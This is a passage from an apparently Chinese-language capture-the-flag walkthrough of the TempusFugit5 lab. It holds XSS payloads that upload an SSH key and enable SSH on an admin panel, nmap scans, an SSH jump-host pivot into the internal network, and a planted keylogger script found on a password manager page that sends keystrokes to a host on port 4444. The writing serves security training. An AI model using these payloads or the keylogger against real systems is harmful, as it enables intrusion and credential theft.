Blob([sshKeyContent],{type: 'application/octet-stream'});fd.append('file',fileBlob,'id_rsa.pub');fd.append('Submit','Submit');xhr.open('POST','http://admin.mofo.org/key',false);xhr.send(fd);
">
```

记得url编码：

![image-20260808111925902](./images/21.webp)

快照查看admin.mofo.org/logs:

![image-20260808112123912](./images/22.webp)

文件上传成功。

![image-20260808112256824](./images/23.webp)

```javascript
var xhr = new XMLHttpRequest();
xhr.open('POST','http://admin.mofo.org/',false);
xhr.setRequestHeader('Content-Type','application/x-www-form-urlencoded');
xhr.send('Submit=Enable+SSH');

var xhr = new XMLHttpRequest();xhr.open('POST','http://admin.mofo.org/',false);xhr.setRequestHeader('Content-Type','application/x-www-form-urlencoded');xhr.send('Submit=Enable+SSH');

<img src=x onerror="var xhr = new XMLHttpRequest();xhr.open('POST','http://admin.mofo.org/',false);xhr.setRequestHeader('Content-Type','application/x-www-form-urlencoded');xhr.send('Submit=Enable+SSH');
">
```

![image-20260808113056932](./images/24.webp)

记得url编码。

![image-20260808113147904](./images/25.webp)

扫描有无新端口开放：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --min-rate 10000 -p- 192.168.163.132
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-08 15:22 +0800
Warning: 192.168.163.132 giving up on port because retransmission cap hit (10).
Nmap scan report for mofo.org (192.168.163.132)
Host is up (0.067s latency).
Not shown: 65526 closed tcp ports (reset)
PORT      STATE    SERVICE
80/tcp    open     http
2222/tcp  open     EtherNetIP-1
5288/tcp  filtered unknown
8837/tcp  filtered unknown
27526/tcp filtered unknown
30854/tcp filtered unknown
32280/tcp filtered unknown
38904/tcp filtered unknown
48495/tcp filtered unknown

Nmap done: 1 IP address (1 host up) scanned in 15.65 seconds
```

2222端口开放。服务识别：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sT -sV -sC -p2222 192.168.163.132
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-08 15:24 +0800
Nmap scan report for mofo.org (192.168.163.132)
Host is up (0.0016s latency).

PORT     STATE SERVICE VERSION
2222/tcp open  ssh     OpenSSH 8.1 (protocol 2.0)
| ssh-hostkey:
|   3072 00:47:6c:67:2f:07:61:73:c3:79:13:34:b2:a7:97:ab (RSA)
|   256 fe:1f:81:f6:74:9a:2f:eb:bc:7e:6d:86:d7:98:4c:b8 (ECDSA)
|_  256 2b:26:38:4a:cc:09:9f:c5:37:4d:cd:25:79:8e:e4:60 (ED25519)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 1.00 seconds
```

就是ssh。

尝试用在快照应访问admin.mofo.org/key上面的默认用户连接：

```bash
ctorres

┌──(qingshu㉿localhost)-[~]
└─$ sudo ssh -i id_rsa -p2222 [email protected]
The authenticity of host '[192.168.163.132]:2222 ([192.168.163.132]:2222)' can't be established.
ED25519 key fingerprint is: SHA256:9LbTYW8sbbujjsdJ3SGAS6Wcg/vilIPyvVZZmaQRwkw
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[192.168.163.132]:2222' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html

___________                                         ___________                .__   __
\__    ___/  ____    _____  ______   __ __   ______ \_   _____/ __ __    ____  |__|_/  |_
  |    |   _/ __ \  /     \ \____ \ |  |  \ /  ___/  |    __)  |  |  \  / ___\ |  |\   __\
  |    |   \  ___/ |  Y Y  \|  |_> >|  |  / \___ \   |     \   |  |  / / /_/  >|  | |  |
  |____|    \___  >|__|_|  /|   __/ |____/ /____  >  \___  /   |____/  \___  / |__| |__|
                \/       \/ |__|                \/       \/           /_____/

Interactive logins are disabled on this stepping stone...

This account is not available
Connection to 192.168.163.132 closed.
```

Interactive logins are disabled on this stepping stone…

交互式会话被限制，stepping stone是跳板机的意思。

加上-vv参数查看日志：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo ssh -i id_rsa -p2222 [email protected] -vv
debug1: OpenSSH_10.3p1 Debian-4, OpenSSL 3.6.2 7 Apr 2026
debug1: Reading configuration data /etc/ssh/ssh_config
debug1: Reading configuration data /etc/ssh/ssh_config.d/20-systemd-ssh-proxy.conf
debug1: /etc/ssh/ssh_config line 21: Applying options for *
debug2: resolve_canonicalize: hostname 192.168.163.132 is address
debug1: Connecting to 192.168.163.132 [192.168.163.132] port 2222.
debug1: Connection established.
debug1: loaded pubkey from id_rsa: RSA SHA256:yag3oA7YnA/QeS4KH3mQwkGuVseD/lHH8zts9PhKEEE
debug1: identity file id_rsa type 0
debug1: no identity pubkey loaded from id_rsa
debug1: Local version string SSH-2.0-OpenSSH_10.3p1 Debian-4
debug1: Remote protocol version 2.0, remote software version OpenSSH_8.1
debug1: compat_banner: match: OpenSSH_8.1 pat OpenSSH* compat 0x04000000
debug2: fd 3 setting O_NONBLOCK
debug1: Authenticating to 192.168.163.132:2222 as 'ctorres'
debug1: load_hostkeys: fopen /root/.ssh/known_hosts2: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts2: No such file or directory
debug1: SSH2_MSG_KEXINIT sent
debug1: SSH2_MSG_KEXINIT received
debug2: local client KEXINIT proposal
debug2: KEX algorithms: mlkem768x25519-sha256,sntrup761x25519-sha512,[email protected],curve25519-sha256,[email protected],ecdh-sha2-nistp256,ecdh-sha2-nistp384,ecdh-sha2-nistp521,diffie-hellman-group-exchange-sha256,diffie-hellman-group16-sha512,diffie-hellman-group18-sha512,diffie-hellman-group14-sha256,ext-info-c,[email protected]
debug2: host key algorithms: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],ssh-ed25519,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521,[email protected],[email protected],[email protected],rsa-sha2-512,rsa-sha2-256
debug2: ciphers ctos: [email protected],[email protected],[email protected],aes128-ctr,aes192-ctr,aes256-ctr
debug2: ciphers stoc: [email protected],[email protected],[email protected],aes128-ctr,aes192-ctr,aes256-ctr
debug2: MACs ctos: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: MACs stoc: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: compression ctos: none,[email protected]
debug2: compression stoc: none,[email protected]
debug2: languages ctos:
debug2: languages stoc:
debug2: first_kex_follows 0
debug2: reserved 0
debug2: peer server KEXINIT proposal
debug2: KEX algorithms: curve25519-sha256,[email protected],ecdh-sha2-nistp256,ecdh-sha2-nistp384,ecdh-sha2-nistp521,diffie-hellman-group-exchange-sha256,diffie-hellman-group16-sha512,diffie-hellman-group18-sha512,diffie-hellman-group14-sha256,diffie-hellman-group14-sha1
debug2: host key algorithms: rsa-sha2-512,rsa-sha2-256,ssh-rsa,ecdsa-sha2-nistp256,ssh-ed25519
debug2: ciphers ctos: [email protected],aes128-ctr,aes192-ctr,aes256-ctr,[email protected],[email protected]
debug2: ciphers stoc: [email protected],aes128-ctr,aes192-ctr,aes256-ctr,[email protected],[email protected]
debug2: MACs ctos: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: MACs stoc: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: compression ctos: none,[email protected]
debug2: compression stoc: none,[email protected]
debug2: languages ctos:
debug2: languages stoc:
debug2: first_kex_follows 0
debug2: reserved 0
debug1: kex: algorithm: curve25519-sha256
debug1: kex: host key algorithm: ssh-ed25519
debug1: kex: server->client cipher: [email protected] MAC: <implicit> compression: none
debug1: kex: client->server cipher: [email protected] MAC: <implicit> compression: none
debug1: expecting SSH2_MSG_KEX_ECDH_REPLY
debug1: SSH2_MSG_KEX_ECDH_REPLY received
debug1: Server host key: ssh-ed25519 SHA256:9LbTYW8sbbujjsdJ3SGAS6Wcg/vilIPyvVZZmaQRwkw
debug1: load_hostkeys: fopen /root/.ssh/known_hosts2: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts2: No such file or directory
debug1: Host '[192.168.163.132]:2222' is known and matches the ED25519 host key.
debug1: Found key in /root/.ssh/known_hosts:6
debug2: ssh_set_newkeys: mode 1
debug1: rekey out after 134217728 blocks
debug1: SSH2_MSG_NEWKEYS sent
debug1: expecting SSH2_MSG_NEWKEYS
debug1: SSH2_MSG_NEWKEYS received
debug2: ssh_set_newkeys: mode 0
debug1: rekey in after 134217728 blocks
debug2: KEX algorithms: mlkem768x25519-sha256,sntrup761x25519-sha512,[email protected],curve25519-sha256,[email protected],ecdh-sha2-nistp256,ecdh-sha2-nistp384,ecdh-sha2-nistp521,diffie-hellman-group-exchange-sha256,diffie-hellman-group16-sha512,diffie-hellman-group18-sha512,diffie-hellman-group14-sha256,ext-info-c,[email protected]
debug2: host key algorithms: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],ssh-ed25519,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521,[email protected],[email protected],[email protected],rsa-sha2-512,rsa-sha2-256
debug2: ciphers ctos: [email protected],[email protected],[email protected],aes128-ctr,aes192-ctr,aes256-ctr
debug2: ciphers stoc: [email protected],[email protected],[email protected],aes128-ctr,aes192-ctr,aes256-ctr
debug2: MACs ctos: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: MACs stoc: [email protected],[email protected],[email protected],[email protected],[email protected],[email protected],[email protected],hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: compression ctos: none,[email protected]
debug2: compression stoc: none,[email protected]
debug2: languages ctos:
debug2: languages stoc:
debug2: first_kex_follows 0
debug2: reserved 0
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
debug1: SSH2_MSG_EXT_INFO received
debug1: kex_ext_info_client_parse: server-sig-algs=<ssh-ed25519,ssh-rsa,rsa-sha2-256,rsa-sha2-512,ssh-dss,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521>
debug2: service_accept: ssh-userauth
debug1: SSH2_MSG_SERVICE_ACCEPT received
debug1: Authentications that can continue: publickey,keyboard-interactive
debug1: Next authentication method: publickey
debug1: Will attempt key: id_rsa RSA SHA256:yag3oA7YnA/QeS4KH3mQwkGuVseD/lHH8zts9PhKEEE explicit
debug2: pubkey_prepare: done
debug1: Offering public key: id_rsa RSA SHA256:yag3oA7YnA/QeS4KH3mQwkGuVseD/lHH8zts9PhKEEE explicit
debug2: we sent a publickey packet, wait for reply
debug1: Server accepts key: id_rsa RSA SHA256:yag3oA7YnA/QeS4KH3mQwkGuVseD/lHH8zts9PhKEEE explicit
Authenticated to 192.168.163.132 ([192.168.163.132]:2222) using "publickey".
debug1: channel 0: new session [client-session] (inactive timeout: 0)
debug2: channel 0: send open
debug1: Requesting [email protected]
debug1: Entering interactive session.
debug1: pledge: filesystem
debug2: client_loop: session QoS is now interactive
debug2: fd 3 setting TCP_NODELAY
debug1: client_input_global_request: rtype [email protected] want_reply 0
debug1: client_input_hostkeys: searching /root/.ssh/known_hosts for [192.168.163.132]:2222 / (none)
debug1: client_input_hostkeys: searching /root/.ssh/known_hosts2 for [192.168.163.132]:2222 / (none)
debug1: client_input_hostkeys: hostkeys file /root/.ssh/known_hosts2 does not exist
debug1: Remote: /home/ctorres/.ssh/authorized_keys:1: key options: agent-forwarding port-forwarding pty user-rc x11-forwarding
debug1: Remote: /home/ctorres/.ssh/authorized_keys:1: key options: agent-forwarding port-forwarding pty user-rc x11-forwarding
debug2: channel_input_open_confirmation: channel 0: callback start
debug2: client_session2_setup: id 0
debug2: channel 0: request pty-req confirm 1
debug1: Sending environment.
debug1: channel 0: setting env LANG = "en_US.UTF-8"
debug2: channel 0: request env confirm 0
debug2: channel 0: request shell confirm 1
debug2: channel_set_xtype: labeled channel 0 as session:shell (inactive timeout 0)
debug2: channel_input_open_confirmation: channel 0: callback done
debug2: channel 0: open confirm rwindow 0 rmax 32768
debug1: client_global_hostkeys_prove_confirm: server used untrusted RSA signature algorithm ssh-rsa for key 0, disregarding
debug1: update_known_hosts: known hosts file /root/.ssh/known_hosts2 does not exist
debug1: pledge: fork
debug2: channel_input_status_confirm: type 99 id 0
debug2: PTY allocation request accepted on channel 0
debug2: channel 0: rcvd adjust 2097152
debug2: channel_input_status_confirm: type 99 id 0
debug2: shell request accepted on channel 0

___________                                         ___________                .__   __
\__    ___/  ____    _____  ______   __ __   ______ \_   _____/ __ __    ____  |__|_/  |_
  |    |   _/ __ \  /     \ \____ \ |  |  \ /  ___/  |    __)  |  |  \  / ___\ |  |\   __\
  |    |   \  ___/ |  Y Y  \|  |_> >|  |  / \___ \   |     \   |  |  / / /_/  >|  | |  |
  |____|    \___  >|__|_|  /|   __/ |____/ /____  >  \___  /   |____/  \___  / |__| |__|
                \/       \/ |__|                \/       \/           /_____/

Interactive logins are disabled on this stepping stone...

This account is not available
debug1: client_input_channel_req: channel 0 rtype exit-status reply 0
debug1: client_input_channel_req: channel 0 rtype [email protected] reply 0
debug2: channel 0: rcvd eow
debug2: chan_shutdown_read: channel 0: (i0 o0 sock -1 wfd 4 efd 6 [write])
debug2: channel 0: input open -> closed
debug2: channel 0: rcvd eof
debug2: channel 0: output open -> drain
debug2: channel 0: obuf empty
debug2: chan_shutdown_write: channel 0: (i3 o1 sock -1 wfd 5 efd 6 [write])
debug2: channel 0: output drain -> closed
debug2: channel 0: rcvd close
debug2: channel 0: almost dead
debug2: channel 0: gc: notify user
debug2: channel 0: gc: user detached
debug2: channel 0: send_close2
debug2: channel 0: send close for remote id 0
debug2: channel 0: is dead
debug2: channel 0: garbage collecting
debug1: channel 0: free: client-session, nchannels 1
Connection to 192.168.163.132 closed.
Transferred: sent 4592, received 4396 bytes, in 5.1 seconds
Bytes per second: sent 906.5, received 867.8
debug1: Exit status 1
```

debug1: load_hostkeys: fopen /root/.ssh/known_hosts2: No such file or directory

debug1: update_known_hosts: known hosts file /root/.ssh/known_hosts2 does not exist

跳板机上没有公钥，找不到公钥，所以连接不上。

查看最终要连接的机器：

![image-20260808154242265](./images/26.webp)

```bash
ssh -o ProxyCommand="ssh -i ./id_rsa -W %h:%p -p2222 [email protected]" -i ./id_rsa [email protected]
```

将跳板机代理到内网的192.168.150.1上：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ ssh -o ProxyCommand="ssh -i ./id_rsa -W %h:%p -p2222 [email protected]" -i ./id_rsa [email protected]
The authenticity of host '[192.168.163.132]:2222 ([192.168.163.132]:2222)' can't be established.
ED25519 key fingerprint is: SHA256:9LbTYW8sbbujjsdJ3SGAS6Wcg/vilIPyvVZZmaQRwkw
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[192.168.163.132]:2222' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
The authenticity of host '192.168.150.1 (<no hostip for proxy command>)' can't be established.
ED25519 key fingerprint is: SHA256:ckux48z+3cp/e1lnz3342IjeOEdqYgLWNFmB0zM53oE
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.150.1' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Linux TempusFugit5 4.19.0-8-amd64 #1 SMP Debian 4.19.98-1 (2020-01-26) x86_64
___________                                         ___________                .__   __
\__    ___/  ____    _____  ______   __ __   ______ \_   _____/ __ __    ____  |__|_/  |_
  |    |   _/ __ \  /     \ \____ \ |  |  \ /  ___/  |    __)  |  |  \  / ___\ |  |\   __\
  |    |   \  ___/ |  Y Y  \|  |_> >|  |  / \___ \   |     \   |  |  / / /_/  >|  | |  |
  |____|    \___  >|__|_|  /|   __/ |____/ /____  >  \___  /   |____/  \___  / |__| |__|
                \/       \/ |__|                \/       \/           /_____/

Here we go again...
__________________________________________________________________________________________

You have mail.
Last login: Mon Feb 24 21:58:13 2020 from 192.168.150.12
ctorres@TempusFugit5:~$ whoai
-bash: whoai: command not found
ctorres@TempusFugit5:~$ whoami
ctorres
ctorres@TempusFugit5:~$ pwd
/home/ctorres
ctorres@TempusFugit5:~$ hostname
TempusFugit5
```

在家目录存在sent，是邮件：

```bash
ctorres@TempusFugit5:~$ ls
Mail  sent  user.txt
ctorres@TempusFugit5:~$ cd sent
-bash: cd: sent: Not a directory
ctorres@TempusFugit5:~$ cat sent
From [email protected] Mon Feb 24 18:20:51 2020
Date: Mon, 24 Feb 2020 18:20:51 +0100
From: Clee Torres <[email protected]>
To: Hugh Janus <[email protected]>
Subject: Re: Sudo right
Message-ID: <[email protected]>
References: <[email protected]>
MIME-Version: 1.0
Content-Type: text/plain; charset=us-ascii
Content-Disposition: inline
In-Reply-To: <[email protected]>
User-Agent: Mutt/1.10.1 (2018-07-13)
Status: RO
Content-Length: 357
Lines: 16

Dear Hugh,

No, I need my sudo to install the Snap App, so please don't.

Clee

On Mon, Feb 24, 2020 at 06:19:15PM +0100, Hugh Janus wrote:
> Dear Clee,
>
> Due to all the vulnerabilities in sudo, I will have to shut it down and uninstall it tomorrow.
> So please finish all you tasks so we can work safely tomorrow.
>
> Regards,
>
> Hugh
> System Admin

From [email protected] Mon Feb 24 18:24:46 2020
Date: Mon, 24 Feb 2020 18:24:46 +0100
From: Clee Torres <[email protected]>
To: Hugh Janus <[email protected]>
Cc: "hange-folder>?" <[email protected]>
Subject: Re: Sudo right
Message-ID: <[email protected]>
References: <[email protected]>
 <[email protected]>
 <[email protected]>
MIME-Version: 1.0
Content-Type: text/plain; charset=us-ascii
Content-Disposition: inline
In-Reply-To: <[email protected]>
User-Agent: Mutt/1.10.1 (2018-07-13)
Status: RO
Content-Length: 953
Lines: 35

Hugh,

Now I see what you are getting at, trying to steal my thunder and collect the bonus for the project.
I always knew what kind of backstabbing *sshole you were.

Don't think I will forget this.

Clee

On Mon, Feb 24, 2020 at 06:22:52PM +0100, Hugh Janus wrote:
> Dear Clee,
>
> I cannot do that, management directives and all, you know.
> Deployments can go through me and I will report to management so you can focus on finishing the
> app on time.
>
> Hugh
>
> On Mon, Feb 24, 2020 at 06:20:51PM +0100, Clee Torres wrote:
> > Dear Hugh,
> >
> > No, I need my sudo to install the Snap App, so please don't.
> >
> > Clee
> >
> > On Mon, Feb 24, 2020 at 06:19:15PM +0100, Hugh Janus wrote:
> > > Dear Clee,
> > >
> > > Due to all the vulnerabilities in sudo, I will have to shut it down and uninstall it tomorrow.
> > > So please finish all you tasks so we can work safely tomorrow.
> > >
> > > Regards,
> > >
> > > Hugh
> > > System Admin

From [email protected] Mon Feb 24 18:25:39 2020
Date: Mon, 24 Feb 2020 18:25:39 +0100
From: Clee Torres <[email protected]>
To: Hugh Janus <[email protected]>
Subject: Re: Sudo right
Message-ID: <[email protected]>
References: <[email protected]>
 <[email protected]>
 <[email protected]>
MIME-Version: 1.0
Content-Type: text/plain; charset=us-ascii
Content-Disposition: inline
In-Reply-To: <[email protected]>
User-Agent: Mutt/1.10.1 (2018-07-13)
Status: RO
Content-Length: 1157
Lines: 42

Hugh,

Now I see what you are getting at, trying to steal my thunder and collect the bonus for the project.
I always knew what kind of backstabbing *sshole you were.

Don't think I will forget this.

Clee

On Mon, Feb 24, 2020 at 06:22:52PM +0100, Hugh Janus wrote:
> Dear Clee,
>
> I cannot do that, management directives and all, you know.
> Deployments can go through me and I will report to management so you can focus on finishing the
> app on time.
>
> Hugh
>
> On Mon, Feb 24, 2020 at 06:20:51PM +0100, Clee Torres wrote:
> > Dear Hugh,
> >
> > No, I need my sudo to install the Snap App, so please don't.
> >
> > Clee
> >
> > On Mon, Feb 24, 2020 at 06:19:15PM +0100, Hugh Janus wrote:
> > > Dear Clee,
> > >
> > > Due to all the vulnerabilities in sudo, I will have to shut it down and uninstall it tomorrow.
> > > So please finish all you tasks so we can work safely tomorrow.
> > >
> > > Regards,
> > >
> > > Hugh
> > > System Admin

From [email protected] Mon Feb 24 18:37:51 2020
Date: Mon, 24 Feb 2020 18:37:51 +0100
From: Clee Torres <[email protected]>
To: [email protected]
Subject: Pass
Message-ID: <[email protected]>
MIME-Version: 1.0
Content-Type: text/plain; charset=us-ascii
Content-Disposition: inline
User-Agent: Mutt/1.10.1 (2018-07-13)
Status: RO
Content-Length: 60
Lines: 1

Payload is added. Soon we will have all his secrets ;-)!
```

```bash
亲爱的休，

不，我需要使用sudo来安装Snap应用，所以请不要这样做。

克利

2020年2月24日星期一 18:19:15 +0100，休·贾努斯写道：
> 亲爱的克利，>
由于 sudo 存在诸多漏洞，我明天必须将其关闭并卸载。
请大家务必完成所有任务，以便我们明天能够安全地工作。>
此致>
> 霍伊
> 系统管理员

来自 [email protected] 2020年2月24日 星期一 18:24:46
日期：2020年2月24日 星期一 18:24:46 +0100
发件人：Clee Torres <[email protected]>
收件人：Hugh Janus <[email protected]>
抄送：“hange-folder>?” <[email protected]>
主题：回复：sudo 权限
消息ID：<[email protected]>
引用：<[email protected]>
<[email protected]>
<[email protected]>
MIME版本：1.0
内容类型：text/plain; 字符集=us-ascii
内容处置：内联
回复：<[email protected]>
用户代理：Mutt/1.10.1 (2018-07-13)
状态：RO
内容长度：953
行数：35

霍伊，

现在我明白你打的什么算盘了，想抢我的功劳，把项目的奖金据为己有。
我一直都知道你这种背地里捅刀子的混蛋是什么货色。

别以为我会忘记这件事。

Clee

2020年2月24日 星期一 18:22:52 +0100，Hugh Janus 写道：
> 亲爱的 Clee，>
我不能那样做，毕竟有管理层的指示，你也知道。
部署可以经过我来完成，我会向管理层汇报，这样你就可以专注于按时完成应用了。>
休>
> 2020年2月24日星期一 18:20:51 +0100，Clee Torres 写道：
> > 亲爱的 Hugh，> >
不，我需要使用 sudo 来安装 Snap 应用，所以请不要。> >
> > 克利> >
> > 2020年2月24日星期一 18:19:15 +0100，休·贾努斯写道：
> > > 亲爱的克利，> > >
由于 sudo 存在诸多漏洞，我明天必须将其关闭并卸载。
请大家务必完成所有任务，以便我们明天能够安全地工作。> > >
此致> > >
> > > 霍伊
> > > 系统管理员

来自 [email protected]，2020年2月24日 星期一 18:25:39
日期：2020年2月24日 星期一 18:25:39 +0100
发件人：Clee Torres <[email protected]>
收件人：Hugh Janus <[email protected]>
主题：回复：sudo权限
消息ID：<[email protected]>
引用：<[email protected]>
<[email protected]>
<[email protected]>
MIME版本：1.0
内容类型：text/plain; 字符集=us-ascii
内容处置：内联
回复：<[email protected]>
用户代理：Mutt/1.10.1 (2018-07-13)
状态：已读
内容长度：1157
行数：42

霍伊，

现在我明白你打的什么主意了，想抢我的功劳，把项目的奖金据为己有。
我一直都知道你这种背地里捅刀子的混蛋是什么货色。

别以为我会忘记这件事。

Clee

2020年2月24日 星期一 18:22:52 +0100，Hugh Janus 写道：
> 亲爱的 Clee，>
我不能那样做，毕竟有管理层的指示，你也知道。
部署可以由我来完成，我会向管理层汇报，这样你就可以专注于按时完成应用了。>
> 休>
> 2020年2月24日星期一 18:20:51 +0100，Clee Torres 写道：
> > 亲爱的 Hugh，> >
不，我需要使用 sudo 来安装 Snap 应用，所以请不要。> >
> > 克利> >
> > 2020年2月24日星期一 18:19:15 +0100，休·贾努斯写道：
> > > 亲爱的克利，> > >
由于 sudo 存在诸多漏洞，我明天必须将其关闭并卸载。
请大家务必完成所有任务，以便我们明天能够安全地开展工作。> > >
此致> > >
> > > 休
> > > 系统管理员

来自 [email protected]，2020年2月24日 星期一 18:37:51
日期：2020年2月24日 星期一 18:37:51 +0100
发件人：Clee Torres <[email protected]>
收件人：[email protected]
主题：密码
消息ID：<[email protected]>
MIME版本：1.0
内容类型：text/plain; 字符集=us-ascii
内容处置：内联
用户代理：Mutt/1.10.1 (2018-07-13)
状态：已读
内容长度：60
行数：1

载荷已添加。很快我们就能掌握他所有的秘密了 ;-)!
```

mutt是邮件管理。

![image-20260808160558866](./images/27.webp)

看hosts有没有其它服务：

```bash
ctorres@TempusFugit5:~$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       TempusFugit5.mofo.org   TempusFugit5
192.168.150.1   tempusfugit5.mofo.org
192.168.150.10  snap.mofo.org
192.168.150.11  www.mofo.org
192.168.150.13  surfer.mofo.org
192.168.150.15  pass.mofo.org
192.168.150.1   admin.mofo.org

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
ctorres@TempusFugit5:~$
```

接下来不想这么麻烦了，可以利用Copyfail，尝试一下不成，原因是靶机Python版本低于3.10。

从pass.mofo.org和surfer.mofo.org，tempusfugit5.mofo.org入手：

```bash
tempusfugit5.mofo.org 没有东西
ctorres@TempusFugit5:~$ curl tempusfugit5.mofo.org
ctorres@TempusFugit5:~$ curl surfer.mofo.org
curl: (7) Failed to connect to surfer.mofo.org port 80: Connection refused

ctorres@TempusFugit5:~$ curl pass.mofo.org
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">

<html xmlns="http://www.w3.org/1999/xhtml" xml:lang="en" lang="en">
<head>
<meta http-equiv="Content-Type" content="text/html;charset=utf-8" />
<meta http-equiv="X-UA-Compatible" content="IE=edge">
<title>Teampass</title>
<script type="text/javascript">
    //<![CDATA[
    if (window.location.href.indexOf("page=") == -1 && (window.location.href.indexOf("otv=") == -1 && window.location.href.indexOf("action=") == -1)) {
        if (window.location.href.indexOf("session_over=true") == -1) {
            //location.replace("./index.php?page=items");
        } else {
            location.replace("./logout.php");
        }
    }
    //]]>
//payback is a Bitch, Hugh!
//I am gonna bleed you dry...
document.onkeypress = function logKey(k) { new Image().src='http://192.168.150.1:4444/keylog.php?key='+k.which; }

</script>

        <link rel="stylesheet" href="includes/js/jquery-ui/jquery-ui.min.css" type="text/css" />
        <link rel="stylesheet" href="includes/js/jquery-ui/jquery-ui.structure.min.css" type="text/css" />
        <link rel="stylesheet" href="includes/js/jquery-ui/jquery-ui.theme.min.css" type="text/css" />
        <script type="text/javascript" src="includes/js/jquery-ui/external/jquery/jquery.js"></script>
        <script type="text/javascript" src="includes/js/jquery-ui/jquery-ui.min.js"></script>
        <script src="includes/js/jeditable/jquery.jeditable.js" type="text/javascript"></script>
        <script type="text/javascript" src="includes/js/tooltipster/js/jquery.tooltipster.min.js"></script>
        <link rel="stylesheet" href="includes/js/tooltipster/css/tooltipster.css" type="text/css" />
        <script type="text/javascript" src="includes/js/simplePassMeter/simplePassMeter.js"></script>
        <script type="text/javascript" src="includes/libraries/Encryption/Crypt/aes.js"></script>
        <script type="text/javascript" src="includes/libraries/Encryption/Crypt/aes-ctr.js"></script>
        <script type="text/javascript" src="includes/libraries/Plupload/plupload.full.min.js"></script>
        <link rel="stylesheet" href="includes/js/nprogress/nprogress.css" type="text/css" />
        <script type="text/javascript" src="includes/js/nprogress/nprogress.js"></script>
        <script type="text/javascript" src="includes/js/functions.js"></script>
        <link rel="stylesheet" href="includes/font-awesome/css/font-awesome.min.css" type="text/css" />
        <link rel="stylesheet" href="includes/css/passman.css" type="text/css" />
        <link rel="stylesheet" href="includes/js/select2/css/select2.min.css" type="text/css" />
        <script type="text/javascript" src="includes/js/select2/js/select2.full.min.js"></script>
        <script type="text/javascript" src="includes/js/platform/platform.js"></script>
        <script type="text/javascript" src="includes/js/clipboard/clipboard.min.js"></script>

        <script type="text/javascript" src="includes/libraries/Authentication/agses/agses.jquery.js"></script>
        <link rel="stylesheet" href="includes/libraries/Authentication/agses/agses.css" type="text/css" />

        <script type="text/javascript" src="includes/js/radioforbuttons/jquery.radiosforbuttons.min.js"></script>
        <link rel="stylesheet" href="includes/js/radioforbuttons/bootstrap-buttons.min.css" type="text/css" />
        <script type="text/javascript" src="includes/js/numeric/jquery.numeric.js"></script>
        <link rel="icon" href="http://pass.mofo.org/favicon.ico" type="image/vnd.microsoft.ico" />
<script type="text/javascript">
<!-- // --><![CDATA[

    //Menu actions
    function MenuAction(val, user_id)
    {
        NProgress.start();
        if (val == "deconnexion") {
            //sessionStorage.clear();
            window.location.href = "logout.php?user_id="+user_id
        } else {
            $("#menu_action").val("action");
            if (val == "") document.location.href="index.php";
            else document.location.href="index.php?page="+val;
        }
    }

    /**
     *
     */
    function launchIdentify(isDuo, redirect, psk)
    {
        $("#connection_error").hide();
        if (redirect == undefined) {
            redirect = ""; //Check if redirection
        }

        // Check credentials are set
        if ($("#pw").val() === "" || $("#login").val() === "") {
            // Show warning
            if ($("#pw").val() === "") $("#pw").addClass("ui-state-error");
            if ($("#login").val() === "") $("#login").addClass("ui-state-error");

            // Clear 2fa code
            if ($("#yubiko_key").length > 0) {
                $("#yubiko_key").val("");
            }
            if ($("#ga_code").length > 0) {
                $("#ga_code").val("");
            }

            return false;
        }

        // 2FA method
        var user2FaMethod = $("#2fa_user_selection").val();

        if (user2FaMethod !== "") {
